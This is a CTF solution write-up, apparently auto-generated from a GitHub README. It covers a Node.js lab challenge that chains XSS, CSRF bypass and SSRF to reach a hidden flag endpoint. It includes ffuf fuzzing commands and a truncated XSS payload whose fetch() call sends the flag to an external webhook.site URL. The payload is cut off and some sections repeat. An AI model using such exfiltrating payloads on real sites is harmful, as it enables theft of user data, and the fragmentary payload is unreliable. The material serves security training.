# Stored XSS 2 CTF Challenge: A Chain of Vulnerabilities

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CFD433B2C4E3DD44`
> Repository: aymanbenayad/CTFLocal-ENSIAS-2026
> Original path: web/Insec_Archive/solve/README.md
> Source: https://github.com/aymanbenayad/CTFLocal-ENSIAS-2026/blob/6ae0d27a4648397d2b4784a3ac4eb8da999f9e35/web/Insec_Archive/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTFLocal ENSIAS 2026
**Difficulty:** 

## Description

This Capture The Flag (CTF) challenge is designed to test your skills in chaining multiple web vulnerabilities, specifically Reflected Cross-Site Scripting (XSS), Cross-Site Request Forgery (CSRF) bypass, and Server-Side Request Forgery (SSRF). The goal is to exfiltrate a hidden flag by exploiting these weaknesses in a Node.js Express application.

## Concept

This Capture The Flag (CTF) challenge is designed to test your skills in chaining multiple web vulnerabilities, specifically Reflected Cross-Site Scripting (XSS), Cross-Site Request Forgery (CSRF) bypass, and Server-Side Request Forgery (SSRF). The goal is to exfiltrate a hidden flag by exploiting these weaknesses in a Node.js Express application.

## Objective

Reproduce the documented solution for Stored XSS 2 CTF Challenge: A Chain of Vulnerabilities and recover the flag.

## Prerequisites

- To run this application, you will need Docker installed. 1. Clone the repository: (Assuming the user has the code locally) This step is assumed to be done by the user before running the Docker commands git clone cd 2. Build the Docker image: docker build -t stored-xss-app . 3. Run the Docker container: docker run -p 3000:3000 stored-xss-app The application will now be running on http://localhost:3

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Fuzzing & Discovery
- Fuzzing & Discovery (command 2)
- The Exploit Payload
- Expected Flag

## Tools

ffuf, dirb, git, docker

## Phases

### recon: Fuzzing & Discovery

To discover the hidden endpoints used in this challenge, you can use a fuzzer like ffuf. Since the sensitive /proxy endpoint only accepts POST requests, you must specify the method: Similarly, you can fuzz for the /flag endpoint (which returns a 403 when accessed directly):

```bash
# Fuzzing for the POST-only proxy endpoint
ffuf -u http://ip:3000/FUZZ -X POST -w /usr/share/wordlists/dirb/common.txt -mc 403,400
```

**Expected:** a  /proxy and /flag response

### recon: Fuzzing & Discovery (command 2)

To discover the hidden endpoints used in this challenge, you can use a fuzzer like ffuf. Since the sensitive /proxy endpoint only accepts POST requests, you must specify the method: Similarly, you can fuzz for the /flag endpoint (which returns a 403 when accessed directly):

```bash
# Fuzzing for the flag endpoint
ffuf -u http://ip:3000/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,403
```

**Expected:** a  /proxy and /flag response

### exploitation: The Exploit Payload

Here is the complete XSS payload you need to inject into the search bar. This payload performs all the steps described above:

Documented artifact:
response.text()).then(flag=>{fetch(`https://webhook.site/4c4df0c7-93bd-414f-b765-82cc36242342?flag=${encodeURIComponent(flag)}` )}) ;">

### flag_recovery: Expected Flag

The final flag is:

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `aymanbenayad/CTFLocal-ENSIAS-2026`
- Path: `web/Insec_Archive/solve/README.md`
- Commit: `6ae0d27a4648397d2b4784a3ac4eb8da999f9e35`
- URL: https://github.com/aymanbenayad/CTFLocal-ENSIAS-2026/blob/6ae0d27a4648397d2b4784a3ac4eb8da999f9e35/web/Insec_Archive/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
